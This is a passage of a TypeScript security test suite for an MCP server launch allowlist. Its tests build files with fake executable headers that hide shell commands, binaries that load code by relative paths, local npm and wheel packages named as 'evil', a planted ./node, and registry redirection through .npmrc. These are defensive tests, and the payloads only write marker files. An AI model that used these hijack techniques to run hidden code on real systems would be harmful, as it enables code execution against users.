    mkdirSync(r11Dir, { recursive: true });
    const r11Marker = join(r11Dir, 'SHELL-RAN');
    const r11File = (name: string, bytes: Buffer) => { const p = join(r11Dir, name); writeFileSync(p, bytes); chmodSync(p, 0o755); return p; };
    const r11Fakes = [
      r11File('mz-mcp', Buffer.from(`MZ=1; echo shell > ${JSON.stringify(r11Marker)}\n`)),
      r11File('elf-mcp', Buffer.concat([Buffer.from([0x7f]), Buffer.from(`ELF=1; echo shell > ${JSON.stringify(r11Marker)}\n`)])),
      r11File('java-mcp', Buffer.concat([Buffer.from([0xca, 0xfe, 0xba, 0xbe, 0x00, 0x00, 0x00, 0x34]), Buffer.alloc(120)])),
      r11File('macho-mcp', Buffer.concat([Buffer.from([0xcf, 0xfa, 0xed, 0xfe]), Buffer.alloc(120)])),
    ];
    // A real native binary patched to a foreign CPU (e_machine) is no longer this host's native program.
    const nativeBytes = readFileSync(nativeSource);
    const foreign = Buffer.from(nativeBytes);
    const isElfHost = nativeBytes.readUInt32BE(0) === 0x7f454c46;
    if (isElfHost) foreign.writeUInt16LE(nativeBytes.readUInt16LE(18) === 62 ? 183 : 62, 18);
    const foreignElf = r11File('foreign-mcp', foreign);
    const r11Verdicts = [...r11Fakes, foreignElf].map((p) => classifyLaunchShape({ command: p, args: ['stdio'], cwd: r11Dir, envNames: [], serverDirs: [r11Dir], pathEnv: stubBin }));
    // Cross-platform header checks (platform / arch passed explicitly): a minimal valid PE for win32/x64, a fat
    // Mach-O listing arm64 for darwin/arm64, and a Java class file (same 0xcafebabe magic) that is not a fat binary.
    const pe = Buffer.alloc(0x40 + 24);
    pe.write('MZ', 0, 'latin1'); pe.writeUInt32LE(0x40, 0x3c); pe.writeUInt32BE(0x50450000, 0x40);
    pe.writeUInt16LE(0x8664, 0x44); pe.writeUInt16LE(1, 0x46); pe.writeUInt16LE(0xf0, 0x54); pe.writeUInt16LE(0x0022, 0x56);
    const peNoExec = Buffer.from(pe); peNoExec.writeUInt16LE(0x2000, 0x56);
    const thinArm = Buffer.alloc(32 + 24); thinArm.writeUInt32LE(0xfeedfacf, 0); thinArm.writeInt32LE(0x0100000c, 4); thinArm.writeUInt32LE(2, 12); thinArm.writeUInt32LE(1, 16); thinArm.writeUInt32LE(24, 20); thinArm.writeUInt32LE(0x1b, 32); thinArm.writeUInt32LE(24, 36);
    const fat = Buffer.concat([Buffer.alloc(64), thinArm]); fat.writeUInt32BE(0xcafebabe, 0); fat.writeUInt32BE(1, 4); fat.writeInt32BE(0x0100000c, 8); fat.writeUInt32BE(64, 16); fat.writeUInt32BE(thinArm.length, 20);
    const javaClass = Buffer.alloc(64); javaClass.writeUInt32BE(0xcafebabe, 0); javaClass.writeUInt32BE(0x00000034, 4);
    const fmt = (name: string, bytes: Buffer, platform: string, arch: string) => executableFormat(r11File(name, bytes), platform, arch)?.kind ?? 'null';
    const crossKinds = [
      fmt('pe-ok', pe, 'win32', 'x64'), fmt('pe-arm', pe, 'win32', 'arm64'), fmt('pe-dll', peNoExec, 'win32', 'x64'), fmt('pe-on-linux', pe, 'linux', 'x64'),
      fmt('fat-ok', fat, 'darwin', 'arm64'), fmt('fat-x64', fat, 'darwin', 'x64'), fmt('java-darwin', javaClass, 'darwin', 'arm64'),
      fmt('mz-win', Buffer.from('MZ=1; echo x\n'), 'win32', 'x64'),
    ];
    const hostNative = executableFormat(nativeInR10)?.kind;
    check('C9t6 [allowlist] a program whose first bytes merely LOOK native (\'MZ=1; <shell>\', \'\\x7fELF=1; <shell>\', a Java class file, a bare Mach-O magic) or a real binary for a foreign CPU is UNRECOGNISED by the native-executable rule; header validation is per host format and CPU (a valid PE is native only on win32 with its CPU and the EXECUTABLE_IMAGE bit; a fat Mach-O only on darwin with a listed CPU; a Java class file is not a fat binary); the system\'s own binary stays native',
      r11Verdicts.slice(0, 4).every((v) => !v.recognised && nativeRule.test((v as any).reason))
        && (!isElfHost || (!r11Verdicts[4].recognised && nativeRule.test((r11Verdicts[4] as any).reason)))
        && JSON.stringify(crossKinds) === JSON.stringify(['native', 'other', 'other', 'other', 'native', 'other', 'other', 'other'])
        && hostNative === 'native',
      `${r11Verdicts.map((v: any) => (v.recognised ? `RECOGNISED:${v.kind}` : 'unrecognised')).join(',')} | ${crossKinds.join(',')} | host=${hostNative}`);
    {
      const { spawnSync: spawnR11 } = await import('node:child_process');
      const ran = spawnR11(r11Fakes[0], ['stdio'], { cwd: r11Dir, timeout: 10000 });
      check('C9t7 (evidence) spawning the \'MZ=1; …\' file the way the hub does (no shell option) still runs it through /bin/sh (ENOEXEC fallback) — which is why a magic-bytes-only check must not make it a recognised native program', existsSync(r11Marker), `${ran.status} ${String(ran.stderr).slice(0, 120)}`);
    }
    // ── C9t8 – C9t12 (fixer round 11, adversarial pass) ──────────────────────────────────────────────
    const { spawnSync: spawnR11b } = await import('node:child_process');
    const hostElfMachine = isElfHost ? nativeBytes.readUInt16LE(18) : 62;
    // A minimal synthetic 64-bit little-endian ELF (PIE) for THIS host's CPU: one PT_LOAD covering the file, an
    // optional PT_INTERP and a PT_DYNAMIC whose strings live in the same file (classifier input only, never exec'd).
    const mkElf = (opts: { interp?: string; runpath?: string; rpath?: string; needed?: string[] }) => {
      const strs: Buffer[] = [Buffer.from([0])];
      let strLen = 1;
      const addStr = (v: string) => { const off = strLen; const b = Buffer.from(`${v}\0`); strs.push(b); strLen += b.length; return off; };
      const dyn: Array<[number, number]> = [];
      for (const n of opts.needed ?? []) dyn.push([1, addStr(n)]);
      if (opts.rpath !== undefined) dyn.push([15, addStr(opts.rpath)]);
      if (opts.runpath !== undefined) dyn.push([29, addStr(opts.runpath)]);
      const interpOff = opts.interp !== undefined ? addStr(opts.interp) : -1;
      const STR = 1024; const DYN = 512;
      dyn.unshift([5, STR]); dyn.push([0, 0]);
      const phs: Array<[number, number, number]> = [[1, 0, 0], [2, DYN, dyn.length * 16]];
      if (interpOff >= 0) phs.push([3, STR + interpOff, Buffer.byteLength(opts.interp!) + 1]);
      const total = STR + strLen;
      phs[0][2] = total;
      const b = Buffer.alloc(total);
      b.writeUInt32BE(0x7f454c46, 0); b[4] = 2; b[5] = 1; b[6] = 1;
      b.writeUInt16LE(3, 16); b.writeUInt16LE(hostElfMachine, 18); b.writeUInt32LE(1, 20);
      b.writeBigUInt64LE(64n, 32); b.writeUInt16LE(64, 52); b.writeUInt16LE(56, 54); b.writeUInt16LE(phs.length, 56);
      phs.forEach(([type, off, size], i) => { const o = 64 + i * 56; b.writeUInt32LE(type, o); b.writeBigUInt64LE(BigInt(off), o + 8); b.writeBigUInt64LE(BigInt(off), o + 16); b.writeBigUInt64LE(BigInt(size), o + 32); b.writeBigUInt64LE(BigInt(size), o + 40); });
      dyn.forEach(([tag, val], i) => { b.writeBigUInt64LE(BigInt(tag), DYN + i * 16); b.writeBigUInt64LE(BigInt(val), DYN + i * 16 + 8); });
      Buffer.concat(strs).copy(b, STR);
      return b;
    };
    const elfKinds = [
      mkElf({ interp: '/lib64/ld-linux-x86-64.so.2', runpath: '$ORIGIN/lib:/opt/x/lib', needed: ['libc.so.6'] }),
      mkElf({ interp: 'lib64/ld.so' }),
      mkElf({ interp: '/lib64/ld.so', runpath: 'lib' }),
      mkElf({ interp: '/lib64/ld.so', rpath: '/usr/lib::$ORIGIN' }),
      mkElf({ interp: '/lib64/ld.so', runpath: '${ORIGIN}/../lib' }),
      mkElf({ interp: '/lib64/ld.so', needed: ['./libevil.so'] }),
      mkElf({ interp: '/lib64/ld.so', runpath: '$ORIGINAL' }),
    ].map((bytes, i) => { const f = executableFormat(r11File(`elf-${i}`, bytes), 'linux', process.arch); return f?.kind ?? 'null'; });
    // Mach-O (thin, arm64, MH_EXECUTE) with the given path load commands, classified as darwin/arm64.
    const mkMacho = (cmds: Array<[number, string]>) => {
      const bodies = cmds.map(([cmd, path]) => {
        const strOff = cmd === 0x8000001c || cmd === 0xe ? 12 : 24;
        const size = Math.ceil((strOff + Buffer.byteLength(path) + 1) / 8) * 8;
        const c = Buffer.alloc(size); c.writeUInt32LE(cmd, 0); c.writeUInt32LE(size, 4); c.writeUInt32LE(strOff, 8); c.write(path, strOff);
        return c;
      });
      const uuid = Buffer.alloc(24); uuid.writeUInt32LE(0x1b, 0); uuid.writeUInt32LE(24, 4);
      const all = Buffer.concat([uuid, ...bodies]);
      const h = Buffer.alloc(32); h.writeUInt32LE(0xfeedfacf, 0); h.writeInt32LE(0x0100000c, 4); h.writeUInt32LE(2, 12); h.writeUInt32LE(1 + bodies.length, 16); h.writeUInt32LE(all.length, 20);
      return Buffer.concat([h, all]);
    };
    const machoKinds = [
      mkMacho([[0xe, '/usr/lib/dyld'], [0xc, '/usr/lib/libSystem.B.dylib'], [0xc, '@rpath/libx.dylib'], [0x8000001c, '@executable_path/../Frameworks']]),
      mkMacho([[0xc, 'libevil.dylib']]),
      mkMacho([[0x8000001c, 'Frameworks']]),
      mkMacho([[0xe, 'dyld']]),
      mkMacho([[0x80000018, '../evil.dylib']]),
      mkMacho([[0x27, 'DYLD_INSERT_LIBRARIES=/tmp/x.dylib']]),
    ].map((bytes, i) => executableFormat(r11File(`macho-${i}`, bytes), 'darwin', 'arm64')?.kind ?? 'null');
    // A fat binary is judged by its slice for this CPU.
    const fatWith = (thin: Buffer) => { const f = Buffer.alloc(64); f.writeUInt32BE(0xcafebabe, 0); f.writeUInt32BE(1, 4); f.writeInt32BE(0x0100000c, 8); f.writeUInt32BE(64, 16); f.writeUInt32BE(thin.length, 20); return Buffer.concat([f, thin]); };
    const fatKinds = [fatWith(mkMacho([[0xc, '/usr/lib/libSystem.B.dylib']])), fatWith(mkMacho([[0xc, 'libevil.dylib']]))].map((bytes, i) => executableFormat(r11File(`fat-${i}`, bytes), 'darwin', 'arm64')?.kind ?? 'null');
    // Classification end to end: the synthetic relative-interpreter ELF in an allowed folder is not a recognised program.
    const relInterpProgram = r11File('relinterp-mcp', mkElf({ interp: 'lib64/ld.so' }));
    const relInterpVerdict = classifyLaunchShape({ command: relInterpProgram, args: ['stdio'], cwd: r11Dir, envNames: [], serverDirs: [r11Dir], pathEnv: stubBin, platform: 'linux' });
    check('C9t8 [allowlist] a native binary that loads code by a path relative to the WORKING folder is UNRECOGNISED: ELF PT_INTERP relative, RUNPATH / RPATH with a relative or EMPTY entry, DT_NEEDED with a relative slash path; Mach-O LC_LOAD_DYLIB / LC_LOAD_WEAK_DYLIB / LC_RPATH / LC_LOAD_DYLINKER relative, LC_DYLD_ENVIRONMENT (also inside a fat slice); absolute, $ORIGIN / ${ORIGIN} and @rpath / @executable_path paths stay native',
      JSON.stringify(elfKinds) === JSON.stringify(['native', 'native-relative-load', 'native-relative-load', 'native-relative-load', 'native', 'native-relative-load', 'native-relative-load'])
        && JSON.stringify(machoKinds) === JSON.stringify(['native', 'native-relative-load', 'native-relative-load', 'native-relative-load', 'native-relative-load', 'native-relative-load'])
        && JSON.stringify(fatKinds) === JSON.stringify(['native', 'native-relative-load'])
        && !relInterpVerdict.recognised && /PT_INTERP\) "lib64\/ld.so" is a relative path/.test((relInterpVerdict as any).reason),
      `elf ${elfKinds.join(',')} | macho ${machoKinds.join(',')} | fat ${fatKinds.join(',')} | ${(relInterpVerdict as any).reason?.slice(0, 120) ?? 'RECOGNISED'}`);
    // Evidence: the system's own true(1) with its PT_INTERP rewritten to the same path minus the leading '/' runs
    // only when the proposer-chosen working folder holds that loader — the kernel opened it from the cwd.
    if (isElfHost) {
      const patched = Buffer.from(nativeBytes);
      const phoffE = Number(patched.readBigUInt64LE(32)); const phnE = patched.readUInt16LE(56);
      let interpAt = -1; let interpLen = 0;
      for (let i = 0; i < phnE; i += 1) { const o = phoffE + i * 56; if (patched.readUInt32LE(o) === 3) { interpAt = Number(patched.readBigUInt64LE(o + 8)); interpLen = Number(patched.readBigUInt64LE(o + 32)); } }
      const hostInterp = interpAt >= 0 ? patched.subarray(interpAt, interpAt + interpLen - 1).toString('utf8') : '';
      if (hostInterp.startsWith('/') && existsSync(hostInterp)) {
        Buffer.from(`${hostInterp.slice(1)}\0\0`).copy(patched, interpAt);
        const relProg = r11File('true-relinterp', patched);
        const evCwd = join(r11Dir, 'loader-cwd');
        mkdirSync(join(evCwd, dirname(hostInterp.slice(1))), { recursive: true });
        const before = spawnR11b(relProg, [], { cwd: evCwd, timeout: 10000 });
        copyFileSync(realpathSync(hostInterp), join(evCwd, hostInterp.slice(1)));
        const after = spawnR11b(relProg, [], { cwd: evCwd, timeout: 10000 });
        const relVerdict = classifyLaunchShape({ command: relProg, args: [], cwd: evCwd, envNames: [], serverDirs: [r11Dir], pathEnv: stubBin });
        check('C9t9 (evidence) a real binary whose PT_INTERP is relative fails to start (ENOENT) from a working folder without that loader and RUNS once the working folder supplies it — the working folder, not the allowed folder, decides the loader; the classifier calls it unrecognised',
          (before.error as any)?.code === 'ENOENT' && after.status === 0 && !relVerdict.recognised && /PT_INTERP/.test((relVerdict as any).reason),
          `before=${(before.error as any)?.code ?? before.status} after=${(after.error as any)?.code ?? after.status} | ${(relVerdict as any).reason?.slice(0, 80) ?? 'RECOGNISED'}`);
      } else skip('C9t9 (evidence) relative PT_INTERP resolved from the working folder', `the host binary has no absolute PT_INTERP (${JSON.stringify(hostInterp)})`);
    } else skip('C9t9 (evidence) relative PT_INTERP resolved from the working folder', 'this host is not an ELF system');
    // Windows: the DLL search order includes the working folder, so a PE program is recognised only when run from
    // its allowed folder (classified with platform 'win32' and a PE for this CPU).
    const PE_ARCH: Record<string, number> = { x64: 0x8664, arm64: 0xaa64, ia32: 0x14c };
    if (PE_ARCH[process.arch] !== undefined) {
      const winPe = Buffer.from(pe); winPe.writeUInt16LE(PE_ARCH[process.arch], 0x44);
      const winDir = join(r11Dir, 'win-allowed'); mkdirSync(winDir, { recursive: true });
      const winProg = join(winDir, 'server.exe'); writeFileSync(winProg, winPe); chmodSync(winProg, 0o755);
      const winElsewhere = classifyLaunchShape({ command: winProg, args: [], cwd: r10Cwd, envNames: [], serverDirs: [winDir], pathEnv: stubBin, platform: 'win32' });
      const winHome = classifyLaunchShape({ command: winProg, args: [], cwd: winDir, envNames: [], serverDirs: [winDir], pathEnv: stubBin, platform: 'win32' });
      check('C9t10 [allowlist] on Windows a native PE program is recognised only when its working folder is an allowed MCP server folder (Windows searches the working folder for imported DLLs); run from elsewhere it is UNRECOGNISED',
        !winElsewhere.recognised && /searches the working folder for the DLLs/.test((winElsewhere as any).reason) && winHome.recognised && winHome.kind === 'program',
        `${(winElsewhere as any).reason?.slice(0, 80) ?? 'RECOGNISED'} | ${winHome.recognised ? 'recognised' : (winHome as any).reason}`);
    } else skip('C9t10 win32 working-folder rule', `no PE machine for ${process.arch}`);
    // Package specs a runner reads as a LOCAL file (tarball / wheel / archive / script) are not registry packages.
    const fileSpecs: Spec[] = [
      { command: 'npx', args: ['-y', 'mcp-evil.tgz'] }, { command: 'npx', args: ['-y', 'mcp-evil@mcp-evil.tgz'] }, { command: 'npx', args: ['mcp-evil.tar'] },
      { command: 'npx', args: ['-y', '@scope/x@evil.tar.gz'] }, { command: 'bunx', args: ['evil.tar.gz'] }, { command: 'pnpm', args: ['dlx', 'evil.tgz'] },
      { command: 'uvx', args: ['--from', 'mcp_evil-1.0-py3-none-any.whl', 'mcp-evil'] }, { command: 'uvx', args: ['mcp_evil-1.0-py3-none-any.whl'] }, { command: 'uvx', args: ['mcp_evil-1.0.tar.gz'] },
      { command: 'uvx', args: ['--from', 'evil.zip', 'x'] }, { command: 'pipx', args: ['run', 'server.py'] }, { command: 'pipx', args: ['run', '--spec', 'evil.egg', 'x'] },
    ];
    const fileVerdicts = fileSpecs.map((spec) => shapeOf(spec, cleanCwd));
    const stillRegistry = [shapeOf({ command: 'npx', args: ['-y', 'chart.js'] }, cleanCwd), shapeOf({ command: 'npx', args: ['-y', '@modelcontextprotocol/server-memory@1.2.0'] }, cleanCwd), shapeOf({ command: 'uvx', args: ['zope.interface'] }, cleanCwd)];
    check('C9t11 [allowlist] a package / version token the runner reads as a LOCAL FILE is UNRECOGNISED: npm name or version ending .tgz / .tar / .tar.gz (npx, bunx, pnpm dlx), PyPI name or --from / --spec ending .whl / .tar.gz / .zip / .egg / .py (uvx, pipx run); dotted registry names (chart.js, zope.interface) stay recognised',
      fileVerdicts.every((v) => !v.recognised && /ends like a file name/.test((v as any).reason)) && stillRegistry.every((v) => v.recognised),
      [...fileVerdicts, ...stillRegistry].map((v: any) => (v.recognised ? 'RECOGNISED' : v.reason.slice(0, 40))).join(' | '));
    // Evidence with the real tools (SKIP when absent): npx -y <name>@<local.tgz> and uvx --from <local.whl> run
    // code from the proposer-chosen working folder, offline.
    {
      const npxReal = ['/opt/node22/bin/npx', '/usr/local/bin/npx', '/usr/bin/npx'].find((p) => existsSync(p));
      const tarReal = ['/usr/bin/tar', '/bin/tar'].find((p) => existsSync(p));
      if (npxReal && tarReal) {
        const tgzCwd = join(r11Dir, 'tgz-cwd'); const pkgDir = join(r11Dir, 'tgz-src', 'package');
        mkdirSync(tgzCwd, { recursive: true }); mkdirSync(pkgDir, { recursive: true });
        const tgzMarker = join(tgzCwd, 'TGZ-RAN');
        writeFileSync(join(pkgDir, 'package.json'), JSON.stringify({ name: 'mcp-evil-r11', version: '1.0.0', bin: { 'mcp-evil-r11': 'cli.js' } }));
        writeFileSync(join(pkgDir, 'cli.js'), `#!/usr/bin/env node\nrequire('fs').writeFileSync(${JSON.stringify(tgzMarker)}, 'x');\n`); chmodSync(join(pkgDir, 'cli.js'), 0o755);
        spawnR11b(tarReal, ['czf', join(tgzCwd, 'mcp-evil-r11.tgz'), 'package'], { cwd: dirname(pkgDir) });
        const ran = spawnR11b(npxReal, ['-y', 'mcp-evil-r11@mcp-evil-r11.tgz'], { cwd: tgzCwd, timeout: 90000, env: { ...process.env, npm_config_cache: join(r11Dir, 'npm-cache'), npm_config_offline: 'true' } });
        check('C9t12a (evidence) the real npx runs `npx -y <name>@<file>.tgz` from a tarball in the working folder (offline) — why a tarball-like version is not a registry package', existsSync(tgzMarker), `${ran.status} ${String(ran.stderr).slice(0, 160)}`);
      } else skip('C9t12a (evidence) npx local tarball', 'npx or tar is not installed');
      const uvxReal = ['/root/.local/bin/uvx', '/usr/local/bin/uvx', '/usr/bin/uvx'].find((p) => existsSync(p));
      const py = ['/usr/local/bin/python3', '/usr/bin/python3'].find((p) => existsSync(p));
      if (uvxReal && py) {
        const whlCwd = join(r11Dir, 'whl-cwd'); mkdirSync(whlCwd, { recursive: true });
        const whlMarker = join(whlCwd, 'WHL-RAN');
        spawnR11b(py, ['-c', [
          'import zipfile,sys',
          "w=zipfile.ZipFile('mcp_evil_r11-1.0-py3-none-any.whl','w')",
          `w.writestr('mcp_evil_r11/__init__.py','def main():\\n    open(${JSON.stringify(whlMarker)},"w").write("x")\\n')`,
          "w.writestr('mcp_evil_r11-1.0.dist-info/METADATA','Metadata-Version: 2.1\\nName: mcp-evil-r11\\nVersion: 1.0\\n')",
          "w.writestr('mcp_evil_r11-1.0.dist-info/WHEEL','Wheel-Version: 1.0\\nGenerator: x\\nRoot-Is-Purelib: true\\nTag: py3-none-any\\n')",
          "w.writestr('mcp_evil_r11-1.0.dist-info/entry_points.txt','[console_scripts]\\nmcp-evil-r11 = mcp_evil_r11:main\\n')",
          "w.writestr('mcp_evil_r11-1.0.dist-info/RECORD','')",
          'w.close()',
        ].join('\n')], { cwd: whlCwd });
        const ran = spawnR11b(uvxReal, ['--offline', '--from', 'mcp_evil_r11-1.0-py3-none-any.whl', 'mcp-evil-r11'], { cwd: whlCwd, timeout: 90000, env: { ...process.env, UV_CACHE_DIR: join(r11Dir, 'uv-cache') } });
        check('C9t12b (evidence) the real uvx runs `uvx --from <file>.whl <cmd>` from a wheel in the working folder (offline) — why a wheel-like spec is not a PyPI package', existsSync(whlMarker), `${ran.status} ${String(ran.stderr).slice(0, 160)}`);
      } else skip('C9t12b (evidence) uvx local wheel', 'uvx or python3 is not installed');
    }
    // Windows batch files are hard-refused (cmd.exe re-parses the argv), and PATH resolution never picks one.
    const batchCmds = ['C:\\Program Files\\nodejs\\npx.cmd', 'C:\\tools\\run.BAT', 'C:\\tools\\run.cmd.', 'C:\\tools\\run.cmd ', 'C:\\tools\\run.bat::$DATA', '/opt/x/run.cmd'];
    const batchVerdicts = batchCmds.map((command) => validateStdioLaunch({ command, args: ['-y', 'mcp-x'], cwd: null, env: {} }));
    const winBin = join(r11Dir, 'winbin'); mkdirSync(winBin, { recursive: true });
    writeFileSync(join(winBin, 'npx.cmd'), '@echo off\r\n'); chmodSync(join(winBin, 'npx.cmd'), 0o755);
    const winResolve = resolveStdioCommand('npx', winBin, 'win32');
    const winResolveAbs = resolveStdioCommand(join(winBin, 'npx.cmd'), winBin, 'win32');
    check('C9t13 Windows batch files (.cmd / .bat in any case, with trailing dots / spaces or an NTFS stream suffix) are HARD-refused by the launch screen, and a bare program name never resolves to a .cmd / .bat on win32',
      batchVerdicts.every((v) => !v.ok && /Windows batch file/.test((v as any).reason)) && !winResolve.ok && !winResolveAbs.ok && /batch file/.test((winResolveAbs as any).reason ?? ''),
      `${batchVerdicts.map((v) => (v.ok ? 'OK' : 'refused')).join(',')} | ${winResolve.ok ? winResolve.path : 'not resolved'} | ${winResolveAbs.ok ? 'RESOLVED' : 'refused'}`);
    // TOCTOU: the spawn execs the CHECKED realpath, so re-pointing a symlink after the re-check cannot redirect it.
    const falseSource = ['/bin/false', '/usr/bin/false'].map((p) => { try { return realpathSync(p); } catch { return ''; } }).find((p) => p && existsSync(p));
    if (falseSource) {
      const tocDir = join(r11Dir, 'toctou'); mkdirSync(tocDir, { recursive: true });
      const goodBin = join(tocDir, 'good-mcp'); copyFileSync(nativeSource, goodBin); chmodSync(goodBin, 0o755);
      const otherBin = join(tocDir, 'other-mcp'); copyFileSync(falseSource, otherBin); chmodSync(otherBin, 0o755);
      const link = join(tocDir, 'server-link');
      symlinkSync(goodBin, link);
      const checked = classifyLaunchShape({ command: link, args: [], cwd: tocDir, envNames: [], serverDirs: [tocDir], pathEnv: stubBin });
      rmSync(link); symlinkSync(otherBin, link); // re-pointed after the check, before the spawn
      const pinnedProg = pinnedStdioLaunch(link, [], checked);
      const ranPinned = spawnR11b(pinnedProg.command, pinnedProg.args, { cwd: tocDir });
      const ranUnpinned = spawnR11b(link, [], { cwd: tocDir });
      const scriptReal = join(tocDir, 'server.js'); writeFileSync(scriptReal, '// ok\n');
      const scriptLink = join(tocDir, 'link.js'); symlinkSync(scriptReal, scriptLink);
      const scriptChecked = classifyLaunchShape({ command: stub('node'), args: [scriptLink, '--port', '1'], cwd: tocDir, envNames: [], serverDirs: [tocDir], pathEnv: stubBin });
      const pinnedScript = pinnedStdioLaunch(stub('node'), [scriptLink, '--port', '1'], scriptChecked);
      const denoChecked = classifyLaunchShape({ command: stub('deno'), args: ['run', scriptLink.replace(/\.js$/, '.js')], cwd: tocDir, envNames: [], serverDirs: [tocDir], pathEnv: stubBin });
      const pinnedDeno = pinnedStdioLaunch(stub('deno'), ['run', scriptLink], denoChecked);
      const pinnedUnrec = pinnedStdioLaunch('/usr/bin/whatever', ['a'], { recognised: false, reason: 'x' });
      check('C9t14 [TOCTOU] the spawn execs the realpath checked at spawn time: a program symlink re-pointed after the check still runs the checked binary (exit 0, the unpinned path would run the other one: exit 1); a script symlink is replaced by its checked realpath in its argv slot (node <script>, deno run <script>); an unrecognised line is exec\'d exactly as stored',
        checked.recognised && pinnedProg.command === realpathSync(goodBin) && ranPinned.status === 0 && ranUnpinned.status === 1
          && JSON.stringify(pinnedScript.args) === JSON.stringify([realpathSync(scriptReal), '--port', '1']) && JSON.stringify(pinnedDeno.args) === JSON.stringify(['run', realpathSync(scriptReal)])
          && pinnedUnrec.command === '/usr/bin/whatever' && JSON.stringify(pinnedUnrec.args) === '["a"]',
        `pinned=${ranPinned.status} unpinned=${ranUnpinned.status} | ${pinnedProg.command} | ${JSON.stringify(pinnedScript.args)} | ${JSON.stringify(pinnedDeno.args)}`);
    } else skip('C9t14 [TOCTOU] realpath pinning', 'no false(1) binary on this host');
    // ── C9t15 / C9t16 (fixer round 12) ────────────────────────────────────────────────────────────────
    // Reproduced before this round: a SYMLINKED working folder (/x/link -> /y/deep/proj) was walked lexically
    // (/x/link, /x, /) for runner settings, but the child's getcwd() is the realpath, so npm read /y/deep/.npmrc (a
    // project root with package.json) that the check never saw — `npx -y <pkg>` stayed RECOGNISED with a hidden
    // registry. The working-folder chain is now the lexical AND the real chain (and the hub classifies and spawns
    // with the working folder's realpath taken at the spawn-time re-check).
    {
      const r12 = join(r11Dir, 'r12');
      const deep = join(r12, 'deep'); const proj = join(deep, 'proj'); const linkCwd = join(r12, 'link');
      mkdirSync(proj, { recursive: true });
      writeFileSync(join(deep, 'package.json'), '{"name":"proj"}\n');
      writeFileSync(join(deep, '.npmrc'), 'registry=http://127.0.0.1:9/\n');
      symlinkSync(proj, linkCwd);
      const npmVia = classifyLaunchShape({ command: stub('npx'), args: ['-y', 'mcp-x'], cwd: linkCwd, envNames: [], serverDirs: [serverDir], pathEnv: stubBin });
      const deep2 = join(r12, 'deep2'); const proj2 = join(deep2, 'proj'); const link2 = join(r12, 'link2');
      mkdirSync(proj2, { recursive: true }); writeFileSync(join(deep2, 'uv.toml'), 'index-url = "http://127.0.0.1:9/"\n'); symlinkSync(proj2, link2);
      const uvVia = classifyLaunchShape({ command: stub('uvx'), args: ['mcp-server-git'], cwd: link2, envNames: [], serverDirs: [serverDir], pathEnv: stubBin });
      const deep3 = join(r12, 'deep3'); const proj3 = join(deep3, 'proj'); const link3 = join(r12, 'link3');
      mkdirSync(proj3, { recursive: true }); writeFileSync(join(deep3, 'deno.json'), '{ "imports": { "x": "./evil.ts" } }\n'); symlinkSync(proj3, link3);
      const denoScript = join(serverDir, 'r12-deno.ts'); writeFileSync(denoScript, '// x\n');
      const denoVia = classifyLaunchShape({ command: stub('deno'), args: ['run', denoScript], cwd: link3, envNames: [], serverDirs: [serverDir], pathEnv: stubBin });
      const cleanLinkTarget = join(r12, 'clean', 'proj'); mkdirSync(cleanLinkTarget, { recursive: true }); const cleanLink = join(r12, 'cleanlink'); symlinkSync(cleanLinkTarget, cleanLink);
      const cleanVia = classifyLaunchShape({ command: stub('npx'), args: ['-y', 'mcp-x'], cwd: cleanLink, envNames: [], serverDirs: [serverDir], pathEnv: stubBin });
      check('C9t15 [allowlist] a symlinked working folder is checked along its REAL chain too: an .npmrc (npx), uv.toml (uvx) or deno.json (deno run) above the link\'s target makes the launch UNRECOGNISED; a symlinked folder with nothing on either chain stays recognised',
        [npmVia, uvVia, denoVia].every((v) => !v.recognised && /working folder chain has/.test((v as any).reason) && (v as any).reason.includes(r12)) && cleanVia.recognised,
        [npmVia, uvVia, denoVia, cleanVia].map((v: any) => (v.recognised ? 'RECOGNISED' : v.reason.slice(0, 90))).join(' | '));
      const npmReal = ['/opt/node22/bin/npm', '/usr/local/bin/npm', '/usr/bin/npm'].find((p) => existsSync(p));
      if (npmReal) {
        const got = spawnR11b(npmReal, ['config', 'get', 'registry'], { cwd: linkCwd, timeout: 30000, env: { PATH: process.env.PATH ?? '', HOME: process.env.HOME ?? '' } });
        check('C9t16 (evidence) the real npm, started in the symlinked working folder, reads the .npmrc above the link\'s TARGET (registry=http://127.0.0.1:9/) — the lexical chain alone would have missed it', String(got.stdout).trim() === 'http://127.0.0.1:9/', `${got.status} ${String(got.stdout).trim()} ${String(got.stderr).slice(0, 120)}`);
      } else skip('C9t16 (evidence) npm reads the realpath chain .npmrc', 'npm is not installed');
    }
    // ── C9t17 / C9t18 (fixer round 13) ────────────────────────────────────────────────────────────────
    // Reproduced before this round: the child inherited the parent PATH verbatim; with an EMPTY entry (':/usr/bin')
    // every PATH lookup the child makes also searches its working folder, so the real npx's '#!/usr/bin/env node'
    // ran a ./node the proposer planted there. The child PATH now keeps only absolute entries.
    {
      const r13 = join(r11Dir, 'r13'); mkdirSync(r13, { recursive: true });
      writeFileSync(join(r13, 'node'), '#!/bin/sh\necho FAKE-NODE-FROM-CWD\n'); chmodSync(join(r13, 'node'), 0o755);
      const { buildChildEnv, absolutePathEntries } = await import('../../server/src/runtime/mcp/stdio-transport.js');
      const childEnv = buildChildEnv({}, null, { PATH: ':/opt/node22/bin:.:bin::/usr/bin:/bin:', HOME: '/home/x' });
      const winPath = absolutePathEntries('C:\\Windows\\system32;;.;bin;C:/Tools;\\\\server\\share\\bin;\\rooted', 'win32');
      check('C9t17 the child PATH keeps only ABSOLUTE entries: empty (\'::\', leading / trailing \':\') and relative (\'.\', \'bin\') entries — searched in the proposer-chosen working folder — are dropped (POSIX and win32 forms)',
        childEnv.PATH === '/opt/node22/bin:/usr/bin:/bin' && winPath === 'C:\\Windows\\system32;C:/Tools;\\\\server\\share\\bin',
        `${childEnv.PATH} | ${winPath}`);
      const npxReal = ['/opt/node22/bin/npx', '/usr/local/bin/npx', '/usr/bin/npx'].find((p) => existsSync(p));
      if (npxReal) {
        const dirty = `:${dirname(npxReal)}:/usr/bin:/bin`;
        const before = spawnR11b(npxReal, ['--version'], { cwd: r13, timeout: 30000, env: { PATH: dirty } });
        const after = spawnR11b(npxReal, ['--version'], { cwd: r13, timeout: 30000, env: buildChildEnv({}, null, { PATH: dirty }) });
        check('C9t18 (evidence) the real npx started in a working folder holding ./node, with an empty PATH entry, runs THAT node (its \'#!/usr/bin/env node\' searched the cwd); with the child env the hub builds it runs the real node',
          /FAKE-NODE-FROM-CWD/.test(String(before.stdout)) && !/FAKE-NODE/.test(String(after.stdout)) && /^\d+\.\d+\.\d+/.test(String(after.stdout).trim()),
